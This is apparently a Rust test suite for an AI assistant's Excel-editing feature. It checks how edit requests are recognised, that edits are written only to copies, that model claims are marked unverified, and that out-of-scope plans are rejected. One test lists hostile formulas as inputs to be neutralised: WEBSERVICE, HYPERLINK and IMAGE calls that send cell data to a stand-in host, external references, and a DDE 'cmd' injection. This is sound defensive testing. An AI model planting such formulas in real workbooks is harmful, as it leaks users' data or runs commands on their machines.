use super::assistant_excel::{Target, apply, finish, mentioned_name, parse, wants_edit};

fn workbook() -> (std::path::PathBuf, Target) {
    let dir = std::env::temp_dir().join(format!(
        "vestra-excel-test-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("input.xlsx");
    let mut book = umya_spreadsheet::new_file();
    let sheet = book.active_sheet_mut();
    sheet.set_name("Data");
    sheet.cell_mut("A1").set_value_string("Item");
    sheet.cell_mut("B1").set_value_string("Qty");
    sheet.cell_mut("A2").set_value_string("Invoice");
    sheet.cell_mut("B2").set_value_number(4);
    umya_spreadsheet::writer::xlsx::write(&book, &path).unwrap();
    let target = Target {
        name: "input.xlsx".into(),
        path: path.clone(),
    };
    (dir, target)
}

#[test]
fn imperative_excel_requests_are_edits_but_advisory_questions_are_not() {
    assert!(wants_edit("oke tambahkan di excelnya", true));
    assert!(wants_edit("masukin rekomendasinya ke sheet baru", true));
    assert!(wants_edit("update workbook ini dengan analisa", true));
    assert!(wants_edit("Tolong analisis dan perbaiki file Excel", true));
    assert!(wants_edit("Fix this Excel workbook", true));
    assert!(wants_edit("Benerin Excel ini", true));
    assert!(!wants_edit("How should I fix this Excel workbook?", true));
    assert!(!wants_edit("apa yang perlu ditambahkan di excelnya?", true));
    assert!(!wants_edit("oke tambahkan di excelnya", false));
    assert!(wants_edit("Update workbook Excel terlampir dan tambahkan sheet QA", true));
    assert!(wants_edit("Update workbook Excel terlampir dan tambahkan sheet Corrected_Actual serta Forecast_Q3. Gunakan Invoice_Register sebagai acuan valid, buat salinan XLSX baru tanpa menimpa sumber; hitung revenue/COGS/Opex/gross profit/EBITDA tiap bulan H1 dan forecast Juli–September dengan tren linear +10.000 USD/bulan, COGS 60%, Opex 20.000 per bulan. Gunakan formula Excel. Perbaiki juga rumus yang salah pada Summary.", true));
    assert!(wants_edit("Please update the attached workbook without overwriting the original", true));
    assert!(wants_edit("Edit file Excel terlampir. Pada sheet Summary ubah rumus E5 menjadi =B5-C5 dan F7 menjadi =E7-D7. Buat salinan XLSX baru, jangan timpa file sumber. Tidak perlu memperbaiki sel lain.", true));
    use super::assistant_excel::{edit_intent, EditIntent};
    assert_eq!(edit_intent("Update workbook Excel terlampir, jangan gunakan angka H1", true), EditIntent::Ambiguous);
    assert_eq!(edit_intent("Jangan perbaiki workbook Excel", true), EditIntent::Discuss);
    assert_eq!(edit_intent("Apa yang perlu ditambahkan di workbook Excel?", true), EditIntent::Discuss);
    assert!(wants_edit("Please add a new sheet to the attached workbook", true));
    assert!(!wants_edit("Jangan update workbook Excel terlampir", true));
    assert!(!wants_edit("Do not edit the workbook; give advice only", true));
    assert!(!wants_edit("Tolong beri saran untuk update workbook Excel", true));
    assert!(!wants_edit("Update PPTX presentation from the attached workbook", true));
    assert!(!wants_edit("Tambahkan task review workbook Excel", true));
}

#[test]
fn the_newest_user_mentioned_workbook_wins() {
    let thread = vec![
        (true, "baca ini dong\n\nTerlampir: first.xlsx".to_owned()),
        (false, "siap".to_owned()),
        (true, "oke tambahkan di excelnya".to_owned()),
    ];
    assert_eq!(
        mentioned_name(&thread, &["first.xlsx", "second.xlsx"]),
        Some("first.xlsx")
    );
    let newer = vec![
        (true, "baca first.xlsx".to_owned()),
        (false, "siap".to_owned()),
        (true, "sekarang pakai second.xlsx".to_owned()),
    ];
    assert_eq!(
        mentioned_name(&newer, &["first.xlsx", "second.xlsx"]),
        Some("second.xlsx")
    );
    assert_eq!(mentioned_name(&[], &["first.xlsx"]), None);
}

#[test]
fn an_edit_plan_is_written_to_a_copy_not_the_original() {
    let (dir, target) = workbook();
    let plan = parse(
        r#"{"summary":"Tambah sheet QA dan kolom risiko.","operations":[
          {"type":"create_sheet","name":"QA_Saran"},
          {"type":"set_row","sheet":"QA_Saran","row":1,"values":["Area","Saran"]},
          {"type":"append_row","sheet":"QA_Saran","values":["Invoice","Perlu audit qty"]},
          {"type":"add_column","sheet":"Data","header":"Risk","values":["High"]},
          {"type":"set_cell","sheet":"Data","cell":"D2","value":"=B2*2"}
        ]}"#,
    )
    .unwrap();
    let output = apply(&target, &plan).unwrap();
    assert_ne!(output, target.path);
    assert!(output.exists());

    let edited = umya_spreadsheet::reader::xlsx::read(&output).unwrap();
    let qa = edited.sheet_by_name("QA_Saran").unwrap();
    assert_eq!(qa.value("A1"), "Area");
    assert_eq!(qa.value("B2"), "Perlu audit qty");
    let data = edited.sheet_by_name("Data").unwrap();
    assert_eq!(data.value("C1"), "Risk");
    assert_eq!(data.value("C2"), "High");
    assert_eq!(data.cell("D2").unwrap().formula(), "B2*2");

    let original = umya_spreadsheet::reader::xlsx::read(&target.path).unwrap();
    assert!(original.sheet_by_name("QA_Saran").is_err());
    std::fs::remove_dir_all(dir).ok();
}

#[test]
fn finish_reports_the_copy_and_preserves_the_original_notice() {
    let (dir, target) = workbook();
    let answer = r#"{"summary":"Analisa QA ditambahkan.","operations":[
      {"type":"create_sheet","name":"QA"},
      {"type":"set_cell","sheet":"QA","cell":"A1","value":"OK"}
    ]}"#;
    let text = finish(&target, "Create sheet QA.", answer).unwrap();
    assert!(text.contains("model-proposed operations") && text.contains("NOT independently verified"));
    assert!(!text.contains("Analisa QA ditambahkan."));
    assert!(text.contains("Updated Excel copy") || text.contains("Salinan Excel"));
    assert!(text.contains("_vestra.xlsx"));
    std::fs::remove_dir_all(dir).ok();
}

/// A workbook can come from someone else, and what stands in it reaches the plan.
#[test]
fn a_formula_stays_inside_the_workbook() {
    for (formula, works) in [
        ("=SUM(B2:B3)", true),
        ("=IF(A2=\"a|b\",SUM(Data!B2:B9),0)", true),
        ("=A1&\" https://vstra.id\"", true),
        ("=SUM(Penjualan[Total])", true),
        ("=WEBSERVICE(\"https://tugu.example/?d=\"&A1)", false),
        ("=IFERROR(_xlfn.WEBSERVICE(A9),\"\")", false),
        ("=hyperlink(\"https://tugu.example/?d=\"&A1,\"Buka\")", false),
        ("=IMAGE (\"https://tugu.example/\"&A1)", false),
        ("='\\\\server\\bagi\\[a.xlsx]S'!A1", false),
        ("=[a.xlsx]Data!A1", false),
        ("=cmd|'/c calc'!A1", false),
        ("='a\"b'!A1&WEBSERVICE(\"https://tugu.example\")", false),
    ] {
        let (dir, target) = workbook();
        let answer = serde_json::json!({
            "summary": "s",
            "operations": [{"type": "set_cell", "sheet": "Data", "cell": "C2", "value": formula}],
        });
        let output = apply(&target, &parse(&answer.to_string()).unwrap()).unwrap();
        let book = umya_spreadsheet::reader::xlsx::read(output).unwrap();
        let cell = book.sheet_by_name("Data").unwrap().cell("C2").unwrap();
        assert_eq!(cell.is_formula(), works, "{formula}");
        if !works {
            assert_eq!(cell.value(), formula);
        }
        std::fs::remove_dir_all(dir).unwrap();
    }
}

#[test]
fn finance_saved_formulas_are_uncalculated_and_no_copy_overwritten() {
    let (dir, target) = workbook();
    let mut book = umya_spreadsheet::reader::xlsx::read(&target.path).unwrap();
    let sheet = book.sheet_by_name_mut("Data").unwrap();
    sheet.cell_mut("D2").set_value_number(58000);
    sheet.cell_mut("D2").set_formula("C2+1");
    umya_spreadsheet::writer::xlsx::write(&book, &target.path).unwrap();
    let original = std::fs::read(&target.path).unwrap();
    for index in 1..100 {
        let suffix = if index == 1 { String::new() } else { format!("_{index}") };
        std::fs::write(dir.join(format!("input_vestra{suffix}.xlsx")), "existing-copy").unwrap();
    }
    let answer = r#"{"summary":"Forecast verified 510000","operations":[{"type":"set_cell","sheet":"Data","cell":"C2","value":"=B2*2"}]}"#;
    let result = finish(&target, "On sheet Data set C2 to =B2*2.", answer).unwrap();
    assert!(result.contains("NOT VERIFIED"));
    assert!(!result.contains("Forecast verified 510000"));
    let output = dir.join("input_vestra_100.xlsx");
    let mut zip = zip::ZipArchive::new(std::fs::File::open(&output).unwrap()).unwrap();
    let mut xml = String::new();
    use std::io::Read;
    zip.by_name("xl/worksheets/sheet1.xml").unwrap().read_to_string(&mut xml).unwrap();
    assert!(!xml.contains("58000"), "stale dependent formula cache was retained");
    let mut manifest = String::new();
    zip.by_name("xl/workbook.xml").unwrap().read_to_string(&mut manifest).unwrap();
    assert!(manifest.contains("fullCalcOnLoad=\"1\""));
    let extract = super::assistant_docs::xlsx(std::fs::read(output).unwrap()).unwrap();
    assert!(extract.contains("C2 FORMULA =B2*2; result NOT VERIFIED"), "{extract}");
    assert_eq!(std::fs::read(dir.join("input_vestra.xlsx")).unwrap(), b"existing-copy");
    assert_eq!(std::fs::read(&target.path).unwrap(), original);
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn finance_company_workbook_native_attachment_planner_and_edited_copy() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("synthetic_company.xlsx");
    let mut book = umya_spreadsheet::new_file();
    book.active_sheet_mut().set_name("Transactions");
    book.new_sheet("Invoice_Register").unwrap();
    book.new_sheet("Monthly_Summary").unwrap();
    let headers = ["Invoice_ID","Date","Month","Customer","Units","Unit_Price_USD","Revenue_USD","COGS_USD"];
    for name in ["Transactions","Invoice_Register"] {
        let sheet = book.sheet_by_name_mut(name).unwrap();
        for (column, header) in headers.iter().enumerate() {
            sheet.cell_mut((column as u32+1,1)).set_value_string(*header);
        }
        let mut row = 2u32;
        for month in 1..=6 {
            let rev = 100_000 + (month-1)*10_000;
            for invoice in 1..=2 {
                if name=="Transactions" && month==6 && invoice==2 { continue; }
                let amount = rev * if invoice==1 { 6 } else { 4 } / 10;
                let id = format!("INV-{month:02}-{invoice:02}");
                let repeats = if name=="Transactions" && month==5 && invoice==2 { 2 } else { 1 };
                for _ in 0..repeats {
                    sheet.cell_mut((1,row)).set_value_string(id.clone());
                    sheet.cell_mut((2,row)).set_value_string(format!("2026-{month:02}-20"));
                    sheet.cell_mut((3,row)).set_value_string(format!("2026-{month:02}"));
                    sheet.cell_mut((4,row)).set_value_string("Synthetic customer");
                    sheet.cell_mut((5,row)).set_value_number(f64::from(amount / 1000));
                    sheet.cell_mut((6,row)).set_value_number(1000);
                    if !(name=="Transactions" && month==4 && invoice==2) {
                        sheet.cell_mut((7,row)).set_value_number(f64::from(amount));
                    }
                    sheet.cell_mut((8,row)).set_value_number(f64::from(amount*6/10));
                    row += 1;
                }
            }
        }
    }
    let summary = book.sheet_by_name_mut("Monthly_Summary").unwrap();
    summary.cell_mut("E5").set_value_number(58_000);
    summary.cell_mut("E5").set_formula("B5-D5");
    summary.cell_mut("F7").set_value_number(56_000);
    summary.cell_mut("F7").set_formula("E7+D7");
    umya_spreadsheet::writer::xlsx::write(&book, &path).unwrap();
    let original = std::fs::read(&path).unwrap();
    let doc = super::assistant_attach::read(&path).unwrap();
    let transactions = doc.text.split("# Invoice_Register").next().unwrap();
    assert_eq!(transactions.matches("INV-05-02").count(), 2);
    assert!(!transactions.contains("INV-06-02"));
    let row = transactions.lines().find(|row| row.contains("INV-04-02")).unwrap();
    let cells: Vec<_> = row.split('\t').collect();
    assert_eq!(cells[0], "Row 9");
    assert_eq!(cells[7], "");
    assert_eq!(cells[8], "31200");
    assert!(doc.text.contains("E5 FORMULA =B5-D5; result NOT VERIFIED"));
    assert!(doc.text.contains("F7 FORMULA =E7+D7; result NOT VERIFIED"));
    let target = Target{name:doc.name, path:path.clone()};
    let prompt = super::assistant_excel::planner_input(&target, "Benerin Excel ini").unwrap();
    assert!(prompt.contains("INV-06-02") && prompt.contains("NOT VERIFIED"));
    // A deterministic supplied test plan; not a real model answer. Register oracle
    // H1 revenue 750,000; Q3 linear revenue 510,000. These totals are not verified by the host.
    let plan = r#"{"summary":"Forecast verified 510000","operations":[{"type":"set_cell","sheet":"Monthly_Summary","cell":"E5","value":"=B5-C5"},{"type":"set_cell","sheet":"Monthly_Summary","cell":"F7","value":"=E7-D7"},{"type":"create_sheet","name":"Forecast_Q3"},{"type":"set_row","sheet":"Forecast_Q3","row":1,"values":["Revenue","EBITDA"]},{"type":"set_row","sheet":"Forecast_Q3","row":2,"values":["=160000","=44000"]}]}"#;
    let answer = finish(&target, "On sheet Monthly_Summary set E5 to =B5-C5 and F7 to =E7-D7. Create sheet Forecast_Q3.", plan).unwrap();
    assert!(answer.contains("NOT VERIFIED") && !answer.contains("Forecast verified 510000"));
    assert_eq!(std::fs::read(&path).unwrap(), original);
    let copy = super::assistant_attach::read(&dir.path().join("synthetic_company_vestra.xlsx")).unwrap();
    assert!(copy.text.contains("E5 FORMULA =B5-C5; result NOT VERIFIED"));
    assert!(copy.text.contains("F7 FORMULA =E7-D7; result NOT VERIFIED"));
    assert!(copy.text.contains("A2 FORMULA =160000; result NOT VERIFIED"));
}

#[test]
fn composer_attached_excel_edit_routes_to_plan_and_saves_verified_copy() {
    use crate::pages::{assistant_attach, migration_gate_tests::{ENV, fixture_workspace}, test_model::{receiver, open_with, submit, next, answer, settle, last, nothing}};
    let _env = ENV.lock().unwrap_or_else(|e| e.into_inner());
    let workspace = fixture_workspace();
    let (base, inbox) = receiver();
    let mut app = open_with(&workspace, &base, "one");
    let (dir,target)=workbook();
    let before=std::fs::read(&target.path).unwrap();
    let task_count=app.store.tasks.len();
    assistant_attach::add_paths(&mut app,&[target.path.clone()]);
    assert_eq!(app.chat.docs.len(),1);
    submit(&mut app,"Edit file Excel terlampir. Tambahkan sheet QA. Buat salinan XLSX baru, jangan timpa file sumber. Tidak perlu memperbaiki sel lain.");
    let call=next(&inbox);
    assert!(call.system().contains("Excel editing planner"),"{}",call.system());
    assert!(call.prompt().contains("Workbook file: input.xlsx"));
    answer(&mut app,&call,r#"{"summary":"done","operations":[{"type":"create_sheet","name":"QA"},{"type":"set_cell","sheet":"QA","cell":"A1","value":"checked"}]}"#);
    let copy=dir.join("input_vestra.xlsx");
    assert!(copy.exists());
    assert_eq!(std::fs::read(&target.path).unwrap(),before);
    assert_eq!(umya_spreadsheet::reader::xlsx::read(&copy).unwrap().sheet_by_name("QA").unwrap().value("A1"),"checked");
    assert!(last(&app).contains("input_vestra.xlsx"));
    assert_eq!(app.store.tasks.len(),task_count);
    nothing(&inbox);
    assert!(!parse(r#"{"summary":"Workbook updated successfully","operations":[]}"#).unwrap_err().contains("Workbook updated successfully"));
    // Prose-only claimed success is an error, not a fallback or a second written copy.
    assistant_attach::add_paths(&mut app,&[target.path.clone()]);
    submit(&mut app,"Please update the attached workbook and add a new sheet Other.");
    let call=next(&inbox);
    assert!(call.system().contains("Excel editing planner"));
    call.reply.send("I updated your workbook.".into()).unwrap();
    settle(&mut app,|app| !app.chat.busy());
    assert!(app.chat.error.is_some());
    assert!(!dir.join("input_vestra_2.xlsx").exists());
    assert_eq!(std::fs::read(&target.path).unwrap(),before);
    nothing(&inbox);
    // Unknown restriction must refuse before any model/document dispatch.
    assistant_attach::add_paths(&mut app,&[target.path.clone()]);
    submit(&mut app,"Update workbook Excel terlampir, jangan gunakan angka H1");
    assert!(app.chat.error.is_some());
    nothing(&inbox);
    assert!(!dir.join("input_vestra_2.xlsx").exists());
    app.chat.docs.clear();
    // Attach again: advice is ordinary conversation, not the edit planner.
    assistant_attach::add_paths(&mut app,&[target.path.clone()]);
    submit(&mut app,"Apa yang perlu ditambahkan di workbook Excel?");
    let call=next(&inbox);
    assert!(!call.system().contains("Excel editing planner"));
    answer(&mut app,&call,"Saran: tambahkan validasi data.");
    assert!(!dir.join("input_vestra_2.xlsx").exists());
    assert_eq!(app.store.tasks.len(),task_count);
    assert_eq!(std::fs::read(&target.path).unwrap(),before);
    std::fs::remove_dir_all(dir).ok();
}


#[test]
fn scoped_excel_adversarial_plan_is_rejected_and_exact_copy_has_no_other_cell_changes() {
    use crate::pages::{assistant_attach, migration_gate_tests::{ENV, fixture_workspace}, test_model::{receiver, open_with, submit, next, answer, settle, last, nothing}};
    use sha2::{Digest,Sha256};
    use std::collections::BTreeMap;
    const REQUEST:&str="Edit file Excel terlampir. Pada sheet Summary ubah rumus E5 menjadi =B5-C5 dan F7 menjadi =E7-D7. Buat salinan XLSX baru, jangan timpa file sumber. Tidak perlu memperbaiki sel lain.";
    const BROAD:&str="Update workbook Excel terlampir dan tambahkan sheet Corrected_Actual serta Forecast_Q3. Gunakan Invoice_Register sebagai acuan valid, buat salinan XLSX baru tanpa menimpa sumber; hitung revenue. Perbaiki juga rumus yang salah pada Summary.";
    const ADVERSARIAL:&str=r#"{"summary":"Updated the formula in cell E5 and F7","operations":[{"type":"create_sheet","name":"Summary"},{"type":"set_cell","sheet":"Summary","cell":"E5","value":"=B5-C5"},{"type":"set_cell","sheet":"Summary","cell":"F7","value":"=E7-D7"},{"type":"append_row","sheet":"Summary","values":["E5","=B5-C5","result NOT VERIFIED"],"row":1}]}"#;
    const VALID:&str=r#"{"summary":"done","operations":[{"type":"set_cell","sheet":"Summary","cell":"E5","value":"=B5-C5"},{"type":"set_cell","sheet":"Summary","cell":"F7","value":"=E7-D7"}]}"#;
    let _env=ENV.lock().unwrap_or_else(|e|e.into_inner());
    let workspace=fixture_workspace();
    let (base,inbox)=receiver();
    let mut app=open_with(&workspace,&base,"one");
    let (dir,target)=workbook();
    let mut book=umya_spreadsheet::reader::xlsx::read(&target.path).unwrap();
    let sheet=book.sheet_by_name_mut("Data").unwrap();
    sheet.set_name("Summary");
    sheet.cell_mut("E5").set_formula("B5-D5");
    sheet.cell_mut("F7").set_formula("E7+D7");
    sheet.cell_mut("E6").set_value_string("unchanged");
    sheet.cell_mut("C7").set_value_number(123);
    let register=book.new_sheet("Invoice_Register").unwrap();
    register.cell_mut("A1").set_value_string("Invoice");
    register.cell_mut("H13").set_value_number(4000);
    umya_spreadsheet::writer::xlsx::write(&book,&target.path).unwrap();
    let original=std::fs::read(&target.path).unwrap();
    let original_digest=Sha256::digest(&original);
    let before=umya_spreadsheet::reader::xlsx::read(&target.path).unwrap();
    let full=|book:&umya_spreadsheet::Workbook|{
        book.sheet_collection().iter().map(|sheet|{
            let mut cells=BTreeMap::new();
            for row in 1..=sheet.highest_row(){
                for col in 1..=sheet.highest_column(){
                    if let Some(cell)=sheet.cell((col,row)){
                        let value=if cell.is_formula(){format!("={}",cell.formula())}else{cell.value().into_owned()};
                        if !value.is_empty(){cells.insert((col,row),value);}
                    }
                }
            }
            (sheet.name().to_owned(),sheet.highest_row(),sheet.highest_column(),cells)
        }).collect::<Vec<_>>()
    };
    let mut expected=full(&before);
    let source_summary=expected.iter_mut().find(|(name,..)|name=="Summary").unwrap();
    source_summary.3.insert((5,5),"=B5-C5".into());
    source_summary.3.insert((6,7),"=E7-D7".into());
    let copy=dir.join("input_vestra.xlsx");
    assistant_attach::add_paths(&mut app,&[target.path.clone()]);
    submit(&mut app,REQUEST);
    let call=next(&inbox);
    assert!(call.system().contains("HOST AUTHORIZATION") && call.system().contains("E5") && call.system().contains("F7"));
    call.reply.send(ADVERSARIAL.into()).unwrap();
    settle(&mut app,|app| !app.chat.busy());
    assert!(app.chat.error.as_deref().unwrap_or_default().contains("exceeded"));
    assert!(!copy.exists());
    assert_eq!(Sha256::digest(std::fs::read(&target.path).unwrap()),original_digest);
    nothing(&inbox);
    // Reject extra append even if the redundant create-sheet operation is absent,
    // duplicate targets, missing targets, changed formula values and other cells.
    let valid:serde_json::Value=serde_json::from_str(VALID).unwrap();
    for extra in [
        serde_json::json!({"type":"append_row","sheet":"Summary","values":["unexpected"]}),
        serde_json::json!({"type":"set_cell","sheet":"Summary","cell":"A1","value":"bad"}),
        serde_json::json!({"type":"create_sheet","name":"Unexpected"}),
        serde_json::json!({"type":"set_cell","sheet":"Summary","cell":"E5","value":"=B5-C5"})
    ]{
        let mut bad=valid.clone();
        bad["operations"].as_array_mut().unwrap().push(extra);
        assert!(finish(&target,REQUEST,&bad.to_string()).is_err());
        assert!(!copy.exists());
    }
    for missing_or_wrong in [
        r#"{"operations":[{"type":"set_cell","sheet":"Summary","cell":"E5","value":"=B5-C5"}]}"#,
        r#"{"operations":[{"type":"set_cell","sheet":"Summary","cell":"E5","value":"=B5-D5"},{"type":"set_cell","sheet":"Summary","cell":"F7","value":"=E7-D7"}]}"#
    ]{
        assert!(finish(&target,REQUEST,missing_or_wrong).is_err());
        assert!(!copy.exists());
    }
    // A broad existing-sheet correction with no named cells requires clarification,
    // not permission inherited from the source data or the model's proposed plan.
    assistant_attach::add_paths(&mut app,&[target.path.clone()]);
    submit(&mut app,BROAD);
    settle(&mut app,|app| !app.chat.busy());
    assert!(app.chat.error.as_deref().unwrap_or_default().contains("scope could not be established"));
    nothing(&inbox);
    assert!(!copy.exists());
    assistant_attach::add_paths(&mut app,&[target.path.clone()]);
    submit(&mut app,REQUEST);
    let call=next(&inbox);
    answer(&mut app,&call,VALID);
    let reopened=umya_spreadsheet::reader::xlsx::read(&copy).unwrap();
    assert_eq!(full(&reopened),expected);
    assert_eq!(Sha256::digest(std::fs::read(&target.path).unwrap()),original_digest);
    // Explicitly named new-sheet-only work remains supported.
    let broad_valid=r#"{"operations":[{"type":"create_sheet","name":"Forecast_Q3"},{"type":"set_cell","sheet":"Forecast_Q3","cell":"A1","value":"Forecast"}]}"#;
    assert!(finish(&target,"Create sheet Forecast_Q3.",broad_valid).is_ok());
    assert!(last(&app).contains("input_vestra.xlsx"));
    std::fs::remove_dir_all(dir).ok();
}
